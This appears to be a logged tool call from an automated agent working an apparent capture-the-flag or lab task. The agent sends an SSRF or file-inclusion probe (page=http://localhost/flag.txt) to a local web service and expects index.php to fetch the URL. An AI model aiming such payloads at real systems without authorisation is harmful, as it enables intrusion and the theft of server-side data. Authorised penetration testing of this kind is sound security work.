# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若index.php使用cURL或file_get_contents处理page参数则可能返回外部文件内容","directly_call_identifier":"ssrf_via_index_page_redirect","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query-params":"page=http://localhost/flag.txt","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32798/"}}
```

